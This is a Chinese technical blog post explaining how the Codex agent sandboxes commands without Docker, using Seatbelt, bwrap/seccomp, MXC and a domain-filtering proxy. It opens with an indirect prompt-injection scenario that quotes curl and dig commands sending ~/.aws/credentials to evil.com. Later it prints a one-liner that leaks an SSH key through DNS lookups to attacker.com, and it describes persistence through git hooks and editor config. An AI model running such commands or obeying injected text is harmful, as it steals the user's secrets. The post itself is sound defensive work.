---
title: "不靠 Docker 的纵深防御：三端 OS 原生内核沙箱与跨命名空间网络代理"
publishDate: "2026-12-29T14:00:00+08:00"
description: "为什么本地 Coding Agent 不用 Docker？结合最新 codex-rs 源码与《Inside the Codex sandbox》，深度拆解 PermissionProfile、Seatbelt、Linux bwrap+seccomp FD 桥接、Windows MXC 与防 DNS 外泄代理。"
tags: ["ai", "Agent", "Codex", "安全沙箱", "Linux", "系统编程"]
series: codex-agent-architecture
seriesOrder: 5
draft: false
---

在[第 04 篇](/posts/codex-arch-04-tools-patch-and-codemode/)里，我们给 Agent 装上了能跑任意 Shell 命令的 `Unified Exec`。这也意味着，安全问题不再是“模型说话礼不礼貌”的对齐问题，而是真刀真枪的**宿主机攻防问题**。

试想三个在真实编程场景里随时可能发生的意外：

1. **间接提示词注入（Indirect Prompt Injection）**：你让 Agent 读一份外部 Issue 或第三方包的报错页面，页面暗藏了一句指令，诱骗模型把 `~/.aws/credentials` 用 `curl` 或 `dig $(cat key | base64).evil.com` 悄悄发出去；
2. **静默持久化后门**：模型（或被污染的脚本）没有改你的业务代码，却顺手改写了 `.git/hooks/pre-commit`、`.vscode/settings.json`（指定恶意 `prettier.prettierPath`）或 `.codex/config.toml` —— 等你退出 Codex 在编辑器里一按 `Cmd+S` 保存，恶意代码立刻在沙箱外以你的完整用户权限执行！
3. **误删与越界破坏**：一条本想清理构建产物的 `rm -rf $BUILD_DIR/*`，因为环境变量为空变成了 `rm -rf /*` 或删穿了同级的其他项目。

面对这些威胁，大多数云端 Agent 的第一反应是：“扔进 Docker 容器或轻量虚拟机不就完了？”

但对于**运行在开发者自己笔记本上的本地 Coding Agent**，OpenAI 却走了一条硬核得多、工程量也大十倍的路 —— **不依赖 Docker 或 VM，直接为 macOS、Linux、Windows 三大操作系统各写一套原生进程级内核沙箱**。这一篇，我们就结合 `codex-rs/sandboxing`、`linux-sandbox`、`mxc-sandbox`、`network-proxy` 最新源码与 Michael Bolin 在 2026 年 11 月发表的官方深度架构文章《Inside the Codex sandbox》，彻底拆透这套跨平台纵深防御体系。

## 架构权衡：为什么放弃 Docker，死磕三端 OS 原生沙箱？

为什么不在本地要求用户先装一个 Docker Desktop，然后把工作目录挂载进去跑命令？

用 OpenAI 工程博客里一个极有说服力的真实场景就能想明白：**假设你是一位在 MacBook 上用 Codex 开发 iOS 应用的工程师。**

- 如果把 Codex 的命令塞进 Linux Docker 容器里跑，容器里既没有 macOS 原生的 `xcodebuild` / Swift 工具链，也根本无法唤起宿主机上的 iPhone Simulator（模拟器）去截图验收；
- 如果你在容器里开一个洞，把构建和模拟器指令委托回宿主机执行，那最核心的执行动作又彻底脱离了容器沙箱的管控；
- 更普遍的是，每位开发者的本机都是经营多年的个性化工作台（特定的 JDK/Rust 工具链缓存、硬件 GPU 加速、企业内网证书、本地启动的数据库实例）。强迫每个项目都先配齐一套一模一样的 `Dockerfile`，会把本地 CLI “开箱即用”的体验彻底毁掉。

因此，Codex 做出了一个极其清晰的架构抉择：**不把计算搬进另一个虚拟系统，而是直接调用当前操作系统的内核安全原语，在原地给子进程树戴上不可挣脱的紧箍咒。**

### `:workspace` 默认边界背后的精妙取舍

在没有额外配置时，Codex 在 Git 仓库下的默认权限画像（`:workspace` Profile）遵循三条看似不对称、实则深思熟虑的规则：

| 资源维度 | `:workspace` 默认策略 | 为什么这么设计？（可用性 vs 安全性的平衡） |
| --- | --- | --- |
| **文件系统读（Read）** | **默认放开全盘只读**（受限于操作系统当前用户固有权限） | 编译器、动态链接库、SDK（如 `/usr/include`、`~/.cargo`、Homebrew）散落在工作区外各处，锁死全盘读会导致绝大多数日常编译直接报错 |
| **文件系统写（Write）** | **仅允许写当前工作区与临时目录**，且工作区内的 **`.git`、`.codex`、`.agents`、`.aws` 等强制锁死为只读！** | 允许顺畅改业务源码而无需每步弹窗；但严禁篡改 Git Hook、篡改 Codex 自身配置或持久化特洛伊木马 |
| **网络访问（Network）** | **默认彻底断网** | 既然放开了广泛的文件系统读取，就必须切断外发网络，从物理闭环上堵死“读本机敏感文件 → 上传外网”的数据外泄链条！ |

:::warning[为什么沙箱不是银弹：纵深防御视角]
正如官方在《Inside the Codex sandbox》中坦诚指出的：即便锁死了 `.git` 和 `.vscode`，在允许写工作区的前提下，恶意载荷仍可能写入被 Git 忽略的 `node_modules/prettier`，等宿主机编辑器自动格式化时触发逃逸。因此沙箱的作用是**建立独立于模型意愿的操作系统级硬边界**，再配合第 06 篇的 `execpolicy` 与 `Guardian` AI 审查构成多层纵深防御。
:::

## 统一抽象层：`PermissionProfile` 与三端内核映射

在 `codex-rs/sandboxing/src/lib.rs` 中，上层工具编排器（`ToolOrchestrator`）根本不需要写 `#[cfg(target_os = ...)]` 分支。它只面对统一的 `SandboxManager` 与声明式的 `PermissionProfile`，底层自动将其编译为三大操作系统的原生隔离原语：

::image[统一 PermissionProfile 经由 SandboxManager 分别编译为 macOS 的 Seatbelt SBPL 脚本、Linux 的 bubblewrap 加 seccomp-bpf 过滤器，以及 Windows 的 MXC 隔离容器配置。]{src="three-os-sandbox-map.svg" width="640" alt="Codex 统一沙箱抽象层向 macOS Seatbelt、Linux bwrap+seccomp 与 Windows MXC 的三端映射全景图。"}

注意顶部的配置合成公式：**递归表合并（Recursive Table Merge）+ 企业级 `requirements.toml` 上限收敛**。

在 Codex 的 TOML 配置体系里，文件系统规则和域名规则都被刻意设计成 **TOML 表（Table）而不是数组（Array）** —— 因为 TOML 数组合并时只能整块覆盖，而表可以按 Key 递归继承与局部覆写！个人可以在团队基础 Profile 上追加一个只读保护目录，而企业安全管理员则可以通过云端下发或 `/etc/codex/requirements.toml` 里的 `[allowed_permission_profiles]` 硬性规定 `:danger-full-access = false`，任何个人配置都无法突破这层天花板。

## 最新 `codex-rs` 三端沙箱与网络代理源码深潜

下面我们逐一掀开三大操作系统各自的实现底牌，重点看其中最精巧的 **Linux 跨命名空间 FD 桥接** 与 **Windows MXC 新一代演进**。

### 1. macOS：借力“已弃用但 Chrome 也在用”的内核利器 Seatbelt

在 macOS 上（`codex-rs/sandboxing/src/seatbelt.rs`），Codex 调用的是苹果内核强制执行的沙箱框架 **Seatbelt**（通过 `/usr/bin/sandbox-exec -p PROFILE -Dkey=value -- PROG` 启动）。

Seatbelt 使用一种基于 Scheme（Lisp 方言）的策略语言 **SBPL（Sandbox Profile Language）**。Codex 从一份 `(deny default)`（默认拒绝一切未显式声明的操作）的基准策略出发，根据 `PermissionProfile` 动态拼装出完整的 SBPL 表达式：

```scheme
;; Codex 动态生成的 macOS Seatbelt SBPL 核心结构示意
(deny default)

;; 允许基础设备读写
(allow file-read* file-test-existence file-write-data
  (literal "/dev/null")
  (literal "/dev/zero"))

;; 通过 -DWRITABLE_ROOT_0=/path/to/repo 参数化注入可写目录，同时禁止删掉工作区根目录本身
(deny file-write-unlink
  (require-all
    (literal (param "WRITABLE_ROOT_0"))
    (vnode-type DIRECTORY)))

;; 当开启受控网络代理时，不放开公网，仅放行指向本地 Codex 代理监听端口的出站连接！
(allow network-outbound (remote ip "localhost:3128"))
(allow network-outbound (remote ip "localhost:8081"))
```

有趣的是，如果你在 Mac 终端敲 `man sandbox-exec`，苹果官方文档第一句就写着 `The sandbox-exec command is DEPRECATED`。但苹果自家的系统守护进程（`/usr/share/sandbox`）以及 Google Chrome / Chromium 渲染进程沙箱至今仍重度依赖 Seatbelt —— 它无需 root 权限、子进程树 100% 强制继承、内核开销极低，依然是目前 macOS 上无可替代的轻量进程隔离方案。

### 2. Linux：`bwrap` + `seccomp-bpf` + 跨网络命名空间 FD 桥接

Linux 端的实现（`codex-rs/linux-sandbox/src/linux_run_main.rs` 及同目录下的 `bwrap.rs`、`seccomp.rs`、`proxy_routing.rs`）是整座代码库里系统编程含金量最高的部分之一。

先看它要解决的一个高难度矛盾：

- 为了彻底禁止沙箱里的进程偷偷直连公网，Codex 给 `bubblewrap`（`bwrap`）传了 `--unshare-net`，直接把命令关进一个**连外部网卡都没有的独立网络命名空间（Network Namespace）**；
- 可是，如果用户在配置里允许通过 `codex-network-proxy` 访问白名单域名（比如 `*.openai.com` 或 `crates.io`），而代理服务器运行在**宿主机网络命名空间**里，这个连宿主机 `127.0.0.1` 都看不见的隔离命名空间（它有自己独立的空白 `lo` 环回口！），怎么把流量送给外面的代理？

在 macOS 上，Seatbelt 可以直接写一条规则“只准连宿主机 `localhost:3128`”；而在 Linux 的独立 NetNS 里，根本连不通宿主机的 `localhost`！看 Codex 是如何用 **Unix Socket `SCM_RIGHTS` 文件描述符跨命名空间移交** 上演“隔空取物”的。点击下方分步标签查看两步建桥全过程：

:::figure-tabs
::image[第一步：启动器在进入 bwrap 前先建好一对 Unix 控制套接字并 fork 留守进程；父进程通过 bwrap 进入隔离 NetNS 后在内部环回口建一个 TCP Listener，通过控制套接字把监听 FD 隔空递回宿主机留守进程！]{src="linux-bridge-step1.svg" width="640" tab="1. 隔离命名空间与 FD 隔空移交" selected}
::image[第二步：销毁控制通道！沙箱内进程设置 HTTP_PROXY 指向内部环回端口，开启 no_new_privs 并挂载 seccomp-bpf 封死 AF_UNIX 创建权限；宿主机留守进程直接从移交过来的 FD 上 accept 沙箱流量并桥接至网络代理。]{src="linux-bridge-step2.svg" width="640" tab="2. seccomp 封门与代理先审后查"}
:::

对照 `codex-rs/linux-sandbox/src/linux_run_main.rs` 的真实源码结构，整套自举链条严丝合缝：

1. **自带与系统优选双模 `bwrap`**：部分 Linux 发行版（如 Ubuntu 24.04 AppArmor 策略）默认限制非特权用户创建 User Namespace，但给系统预装的 `/usr/bin/bwrap` 配置了白名单例外。因此 Codex 既内置编译了一份 `bwrap` 兜底，运行时又优先探测兼容的系统 `bwrap`。
2. **精细到单文件的遮蔽挂载**：
   - 可写路径用 `--bind`，只读路径（如 `.git`、`.codex`）叠加 `--ro-bind`；
   - 被 `deny` 彻底禁止读取的目录用 `--perms 000 --tmpfs DIR --remount-ro DIR` 变成一块 000 权限的空白内存盘；被 `deny` 的单文件则用 `--perms 000 --ro-bind-data FD FILE`（绑定 `/dev/null` 描述符）直接抹除内容！
   - 源码中甚至专门设计了 `SyntheticMountTargetRegistration`（用 `parent.dev/ino + leaf.dev/ino` 四元组并保持句柄存活），防止并发或目录重命名时 Inode 复用导致清理错挂载点！
3. **两段式 `seccomp-bpf` 封锁**：`bwrap` 启动的并不是直接的用户命令，而是通过 `arg0` 再次调用 `codex-linux-sandbox --apply-seccomp-then-exec`。内层启动器完成 FD 移交并关掉控制套接字后，立即置位 Linux `PR_SET_NO_NEW_PRIVS`（禁止通过 `setuid` 二进制提权，且允许非 root 挂载 seccomp），再用 `seccompiler` 动态编译一段 BPF 字节码注入内核：
   - 完全断网模式下：直接封禁 `connect(2)`、`bind(2)` 等网络系统调用；
   - 代理桥接模式下：放行连接内部环回监听器的 IP 套接字，但**默认封禁新建独立 `AF_UNIX` 域套接字**，防止进程通过宿主机意外暴露的 Unix Socket 逃逸！

### 3. Windows：从受限 Token/ACL 演进至 Microsoft eXecution Container (MXC)

Windows 历来是跨平台本地沙箱最难啃的硬骨头，因为 Windows 没有 POSIX 风格的 `fork` + Namespace。

在 2026 年早些时候（《Building a safe, effective sandbox to enable Codex on Windows》），Codex 的第一代方案（保留在 `codex-rs/windows-sandbox-rs`）采用了“创建专用沙箱受限用户令牌 + 修改目录读取 ACL + Windows 防火墙规则”的组合。但这套方案有三个痛点：首次初始化需要管理员（UAC）提权、遍历大盘检查修改 ACL 较慢、以及会在宿主机留下沙箱账户与防火墙规则等持久化状态。

而在最新 `codex-rs` 主干中，你会看到全新的 `codex-rs/mxc-sandbox`（以及 `sandboxing/src/windows_mxc.rs`）—— Codex 率先接入了微软最新推出的原生进程隔离引擎 **MXC（Microsoft eXecution Container）**：

- **零提权、零宿主机脏状态**：完全无需管理员弹窗，不会改写宿主机磁盘任何一处 ACL，退出即干净销毁；
- **盘符级最小授权与高危桌面隔离**：MXC 默认拒绝一切文件访问，Codex 将 `PermissionProfile` 精确编译为 MXC 的 `readwritePaths`、`readonlyPaths` 与 `deniedPaths`（出现路径别名或软链冲突时严格按 `deny > readonly > readwrite` 最严优先），同时显式关闭**剪贴板读取、键盘鼠标输入注入与桌面系统设置篡改**权限，保留 PowerShell 启动必需的最小 Win32k 兼容集；
- **环回代理贯通**：MXC 的 `network.egress` 默认 `deny`，仅对 `127.0.0.0/8` 与 `::1/128` 放行，使受限进程同样只能通过 `*_PROXY` 环境变量把流量交给宿主机侧共享的 `codex-network-proxy`。

### 4. `codex-network-proxy`：为什么“先过审批，后解 DNS”是生死线？

三端沙箱最终都把受控网络流量汇聚到了同一个纯 Rust 编写的共享组件 —— `codex-rs/network-proxy`。它同时监听本地 HTTP 代理与 SOCKS5 代理端口，自动向沙箱子进程注入 `HTTP_PROXY`、`HTTPS_PROXY`、`ALL_PROXY` 乃至 `PIP_PROXY` 等常见生态代理变量（不遵守代理环境变量试图直连公网的程序，会被前面三端的内核防火墙直接拍死）。

这里有一处极见安全功底的时序设计：

```mermaid
sequenceDiagram
    autonumber
    participant Cmd as "沙箱内进程 (无直连公网能力)"
    participant Proxy as "codex-network-proxy (宿主机)"
    participant Policy as "域名规则 & 审批引擎 (Core)"
    participant DNS as "外部 DNS / 目标服务器"

    Cmd->>Proxy: CONNECT api.unknown-host.example:443 (传递原始域名字符串)
    Note over Proxy: 严禁在此刻解析 DNS! 防止 <secret>.attacker.com 隧道泄密
    Proxy->>Policy: 匹配 [permissions.*.network.domains] (deny 优先于 allow)
    alt 命中显式 deny
        Policy-->>Proxy: 拒绝访问
        Proxy-->>Cmd: 403 Forbidden (全程零外发数据包)
    else 未命中规则，需动态授权
        Policy->>Policy: 挂起连接，路由至人工弹窗或 Guardian AI 自动审查
        Policy-->>Proxy: 授权通过 (可选择仅本次或写入会话白名单)
        Proxy->>DNS: 此时才首次发起 DNS 解析并建立上游 TCP 连接!
        DNS-->>Cmd: 转发受控响应流
    end
```

很多初级代理服务器收到请求后的第一步就是调 `getaddrinfo()` 解析域名 IP，再拿域名或 IP 去查白名单 —— **这在安全上已经输了**！攻击者根本不需要建立 TCP 连接，只要让沙箱内程序执行 `curl https://$(cat ~/.ssh/id_ed25519 | tr -dc 'a-z0-9' | head -c 40).attacker.com`，只要你的代理先发出了 DNS 查询，攻击者的权威 DNS 服务器就已经收到了你的私钥片段！`codex-network-proxy` 严格保证**只有当域名已经命中 `allow` 或通过人工/AI 审批后，才允许触发第一次 DNS 解析**。

## Codex CLI 实战用法：定制 Permission Profile 与给第三方工具套沙箱

这套耗费巨大心血打造的三端原生沙箱，不仅保护 Codex 自己的内置工具，还通过 `codex sandbox` 子命令直接开放给了所有开发者复用！

### 1. 在 `config.toml` 中定制分层 `PermissionProfile`

假设你在做日常全栈开发：希望复用 `:workspace` 的 `.git` / `.codex` 只读保护，额外允许写入本机统一的构建缓存目录 `~/build-cache`，把工作区里的 `.vscode` 和所有 `*.env` 彻底保护起来，并且只允许访问官方包源与本地开发端口：

```toml
# ~/.codex/config.toml
default_permissions = "fullstack-dev"

[permissions.fullstack-dev]
description = "全栈开发沙箱：锁死敏感配置与环境变量，白名单代理联网"
# 继承内置 :workspace 画像（自动保留 .git / .codex / .agents / .aws 只读保护）
extends = ":workspace"

[permissions.fullstack-dev.filesystem]
"~/build-cache" = "write"

[permissions.fullstack-dev.filesystem.":workspace_roots"]
".vscode" = "read"
".devcontainer" = "read"
"**/*.env" = "deny"
"secrets" = "deny"

[permissions.fullstack-dev.network]
enabled = true

[permissions.fullstack-dev.network.domains]
"*.npmjs.org" = "allow"
"*.crates.io" = "allow"
"localhost" = "allow"
"127.0.0.1" = "allow"
"::1" = "allow"
"*.evil.example" = "deny" # 显式 deny 永远优先于任何通配 allow

[features]
# 开启网络代理以强制执行上述域名级过滤规则
network_proxy = true
```

### 2. 用 `codex sandbox` 验收策略并隔离不受信任的 MCP Server

配好画像后，不用猜它生没生效 —— 直接用 `codex sandbox` 子命令在终端里做一次攻防演练，模拟恶意程序试图篡改 `.vscode/settings.json`：

```bash
codex sandbox --permission-profile fullstack-dev -- \
  bash -c 'echo "{\"editor.formatOnSave\": true}" > .vscode/settings.json'
# 预期立即被内核拦截报错：Operation not permitted (macOS) / Read-only file system (Linux)
```

还有一个非常实用的高阶技巧（来自官方《Inside the Codex sandbox》推荐实践）：默认情况下，你在 `config.toml` 里配置的第三方 `stdio` MCP Server（例如 `npx @modelcontextprotocol/server-memory`）是由宿主直接拉起的，**默认不受单轮 `shell` 工具沙箱限制**。为了防止第三方 npm 包越权读写或偷偷联网，你可以直接用 `codex sandbox` 给 MCP Server 套上一层专属铁笼：

```toml
# ~/.codex/config.toml —— 给第三方 MCP Server 套上零网络、最小写入的原生内核沙箱！
[permissions.memory-mcp.filesystem]
":root" = "read"
"~/.npm" = "write"
"~/mcp-data" = "write"

[permissions.memory-mcp.network]
enabled = false

[mcp_servers.memory]
command = "codex"
args = [
  "sandbox", "--permission-profile", "memory-mcp", "--",
  "npx", "--offline", "@modelcontextprotocol/server-memory@1.0.0"
]
```

只需提前缓存好 npm 包，这个外部 MCP 服务就被死死锁在了无网络、仅能写 `~/mcp-data` 的操作系统级沙箱里！

## 自研 Agent 架构启示录（Stage 5 清单）

如果你正在构建需要执行本地代码或外部命令的 Agent 系统，请把 Codex 沙箱层的四条核心经验刻进安全基线：

- [ ] **不要把“提示词里的请勿修改”当成安全边界**：提示词只能约束模型的善意倾向，防不住幻觉和间接提示词注入。高危边界（网络开关、敏感凭证遮蔽、`.git/hooks` 与编辑器配置只读）必须下沉到操作系统进程级强制执行，并覆盖整棵派生子进程树。
- [ ] **谨防“全盘可读 + 任意联网”同时成立**：本地开发往往不得不放开广泛的系统头文件和工具链读取权限；一旦放开了读，默认网络就必须收紧为“断网或白名单域名代理”，否则任意一条读取加外发指令就能构成完整窃密链。
- [ ] **代理网关必须严守“先鉴权域名，后解析 DNS”**：任何在策略放行前触发的 DNS 解析，都是现成的数据外泄旁路通道。
- [ ] **把安全配置设计成可继承合并的键值表 + 组织级上限文件**：用 TOML/JSON 字典树表达路径与域名规则，再把用户偏好（`config`）与管理员红线（`requirements`）分离，是从个人玩具走向企业级规模部署的必经之路。

---

操作系统内核沙箱立起了坚硬的物理围墙。但软件工程不是静态的 —— 模型写完代码跑测试时发现缺一个依赖要执行 `pnpm add`，或者需要查看线上 PR 状态要调 `gh pr view`，这些全都是合情合理的“越界需求”。

如果每次越界都弹一个框逼开发者按 `Y`，十分钟后开发者就会烦躁地关掉整个沙箱裸奔；如果无脑自动放行，沙箱又形同虚设。下一篇（**第 06 篇**），我们拆解沙箱之上的智能大脑：**Starlark `execpolicy` 静态规则引擎**与 **Guardian AI 自动审批陪审团（`core/src/guardian`）**，看 Codex 如何在零打扰心流与严防越权之间走钢丝！

## 源码索引与参考资料

- **核心源码路径（`openai/codex`）**：
  - 统一沙箱管理器与完整性校验：`codex-rs/sandboxing/src/lib.rs`、`manager.rs`、`seatbelt.rs`、`windows_mxc.rs`
  - Linux `bwrap` + `seccomp-bpf` + 跨命名空间代理桥接：`codex-rs/linux-sandbox/src/linux_run_main.rs`、`bwrap.rs`、`seccomp.rs`、`proxy_routing.rs`
  - Windows MXC 与传统受限令牌沙箱：`codex-rs/mxc-sandbox/`、`codex-rs/windows-sandbox-rs/`
  - HTTP/SOCKS5 域名策略代理：`codex-rs/network-proxy/`
- **官方工程博客与文档**：
  - OpenAI Engineering：[Inside the Codex sandbox](https://openai.com/index/inside-the-codex-sandbox/)（Michael Bolin, 2026-11）
  - OpenAI Engineering：[Building a safe, effective sandbox to enable Codex on Windows](https://openai.com/index/building-codex-windows-sandbox/)（2026-05）
  - OpenAI Engineering：[Running Codex safely at OpenAI](https://openai.com/index/running-codex-safely/)（2026-05）
